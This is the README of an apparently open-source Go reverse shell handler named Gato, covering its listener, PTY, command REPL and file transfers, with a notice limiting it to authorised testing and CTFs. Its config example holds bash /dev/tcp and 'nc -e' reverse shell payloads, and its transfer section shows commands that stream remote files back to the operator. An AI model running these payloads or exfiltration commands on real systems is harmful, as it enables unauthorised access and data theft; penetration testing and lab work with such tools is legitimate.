# Gato - Reverse Shell Handler

Gato is a reverse shell handler with an interactive PTY, a persistent command REPL, and agentless file transfers over TCP.

> Use Gato only on systems you own or have explicit permission to test. It is intended for authorized security assessments, CTFs, and lab environments.

## Features

- **TCP listener** on a configurable host and port.
- **Interactive PTY** with raw terminal mode and automatic terminal size setup.
- **Persistent command mode** with line editing, history, and command completion.
- **File transfers** using a secondary TCP connection.
- **Transfer backends** for `/dev/tcp` (bash) and `netcat`.
- **Reverse shell payloads** with a built-in selector and listing command.
- **TOML configuration** plus command-line overrides.

## Requirements

- Go 1.26 or newer to build.
- A real terminal (stdin must be a TTY) to start a session.
- Remote shell access:
  - `method = "devtcp"` requires a shell with `/dev/tcp` support, typically `bash`.
  - `method = "netcat"` requires `nc` on the remote host.

## Installation

Build from source:

```bash
git clone https://github.com/0xMoonrise/gato
cd gato
go build -o gato .
```

Or install directly with Go:

```bash
go install github.com/0xMoonrise/gato@latest
```

## Basic Usage

```bash
# Listen on 0.0.0.0:4242 (default)
./gato

# Listen on a specific port
./gato 8080

# Listen on a specific IP and port
./gato 10.0.0.1 8080

# Override the listening port and the interface used for file transfers
./gato -p 8080 -i tun0

# List available reverse shell payloads
./gato revers
# Aliases: ./gato payloads, ./gato shells
```

## Command-Line Options

| Flag | Description |
| --- | --- |
| `-c, --config <path>` | Load a specific TOML configuration file. |
| `-H, --host <host>` | Host to listen on. |
| `-p, --port <port>` | Port to listen on. |
| `-i, --iface <name>` | Local interface used to resolve the file-transfer IP. |
| `-s, --select <index>` | Select a reverse shell payload by zero-based index. |
| `revers` | List available reverse shell payloads. Aliases: `payloads`, `shells`. |

Positional arguments are also supported: `gato [host] [port]`.

## Configuration

Gato searches for `config.toml` in the following order:

1. The current directory.
2. `$XDG_CONFIG_HOME/gato/config.toml`.
3. `~/.config/gato/config.toml`.
4. `/etc/gato/config.toml`.

If `--config` is provided and the file does not exist, Gato returns an error instead of silently falling back to defaults.

### Example `config.toml`

```toml
[listener]
host = "0.0.0.0"
port = "4242"

[interface]
name = "eth0"

[shell]
recipe = [
    "export SHELL=/bin/bash",
    "export TERM=xterm",
    "script -qc /bin/bash /dev/null"
]

# The TOML key is [revers] for backward compatibility.
[revers]
selected = 0
revers = [
    "bash -i >& /dev/tcp/%s/%s 0>&1",
    "nc -e /bin/sh %s %s"
]

[transfer]
timeout = 30
port_start = "0"
method = "devtcp"
```

### Configuration Reference

| Setting | Meaning |
| --- | --- |
| `listener.host` | Address to bind the TCP listener to. Default: `0.0.0.0`. |
| `listener.port` | Port to listen on. Default: `4242`. |
| `interface.name` | Local interface used to discover the IP advertised to the remote host for file transfers. |
| `shell.recipe` | Commands sent after a connection is established to prepare the remote PTY. |
| `revers.selected` | Zero-based index of the preferred payload. |
| `revers.revers` | Payload templates. A template may contain one `%s` (host) or two `%s` placeholders (host, then port). |
| `transfer.timeout` | Seconds to wait for the remote host to connect back. Default: `30`. |
| `transfer.port_start` | Local TCP port used for transfers. `"0"` selects an ephemeral port. |
| `transfer.method` | Transfer backend: `devtcp` (default) or `netcat`/`nc`. |

## Interactive Session

Press `Ctrl+Space` during an active session to enter command mode. The `gato>` prompt remains active after each command, so you can run multiple commands without toggling the mode again.

### Commands

| Command | Description |
| --- | --- |
| `get <remote_file>` | Download a file from the remote host. Alias: `download`. |
| `put <local_file>` | Upload a local file to the remote host. Alias: `upload`. |
| `shell` | Return to the remote shell. Aliases: `back`, `resume`. |
| `clear` | Clear the screen. Alias: `cls`. |
| `help` | Show commands and key bindings. Alias: `?`. |
| `exit` | Close the session. Alias: `quit`. |

### Key Bindings

| Key | Action |
| --- | --- |
| `Ctrl+Space` | Toggle command mode. |
| `Ctrl+]` | Force quit the session. |
| `Enter` | Execute the current command. |
| `Up` / `Down` | Navigate command history. |
| `Left` / `Right` | Move the cursor. |
| `Home` / `End` | Jump to the start or end of the line. |
| `Tab` | Complete a command name. |
| `Ctrl+A` / `Ctrl+E` | Jump to the start or end of the line. |
| `Ctrl+W` | Delete the previous word. |
| `Ctrl+U` / `Ctrl+K` | Delete to the start or end of the line. |
| `Ctrl+C` / `Esc` | Cancel the current line. On an empty line, leave command mode. |
| `Ctrl+D` | On an empty line, leave command mode. |
| `Ctrl+L` | Clear the screen. |

## File Transfers

Gato uses a secondary TCP connection between the remote host and the machine running Gato. File contents travel as raw TCP, so binary files are preserved.

### Download: `get <remote_file>`

1. Gato opens a local TCP listener on `interface.name` and `transfer.port_start`.
2. It sends a remote command that connects back and streams the file.
3. Gato saves the file locally using the remote file's base name.

With `method = "devtcp"`:

```sh
cat 'remote_file' > /dev/tcp/LOCAL_IP/PORT
```

With `method = "netcat"`:

```sh
nc LOCAL_IP PORT < 'remote_file'
```

### Upload: `put <local_file>`

1. Gato opens a local TCP listener on `interface.name` and an ephemeral port.
2. It sends a remote command that connects back and writes the received bytes.
3. Gato streams the local file to the remote host.

With `method = "devtcp"`:

```sh
cat < /dev/tcp/LOCAL_IP/PORT > 'remote_file'
```

With `method = "netcat"`:

```sh
nc LOCAL_IP PORT > 'remote_file'
```

### Why Is This Not Fully "Native"?

Without an agent on the remote host, a reverse-shell handler must use programs already available on that host to move bytes. The current design already uses raw TCP for the actual transfer; only the remote bridge depends on shell features such as `/dev/tcp` or `nc`.

A completely agentless, shell-independent transfer would require either:

- Uploading and executing a small helper binary on the remote host.
- Using an in-band protocol over the existing PTY, for example base64 framing. This is portable through firewalls but slower and more fragile because it shares the interactive terminal.

For most environments, the secondary TCP approach is the most reliable default.

## Troubleshooting

### The remote shell prompt appears after `gato>`

File transfer commands are executed by the remote shell, which echoes the command and prints its own prompt after finishing. That output may arrive after Gato has already redrawn `gato>`. Gato buffers remote output while command mode is active and flushes it on the next redraw, so the result can look like:

```text
gato> root@host:/#
gato>
```

This is cosmetic and does not indicate a failed transfer.

### `Transfer failed` with `/dev/tcp`

The remote shell does not support `/dev/tcp`. Try `method = "netcat"` if `nc` is available, or use a shell such as `bash`.

### `interface "..." not found`

Set `interface.name` in `config.toml` or pass `-i <name>` with the interface that has the IP reachable by the remote host.

### `stdin is not a terminal`

Start Gato from a real interactive terminal. Pipes and non-interactive execution are not supported for sessions.

## Project Layout

```text
main.go                  CLI entry point
internal/cli/            Command-line interface and payload rendering
internal/config/         Configuration model and loading
internal/logging/        Leveled logger
internal/network/        Interface/IP resolution
internal/session/        Listener, PTY setup, key input, line editor, and commands
internal/transfer/       Upload/download implementation and remote bridges
```

## Development

```bash
go build ./...
go vet ./...
gofmt -w .
```

## License

MIT. See [LICENSE](LICENSE).
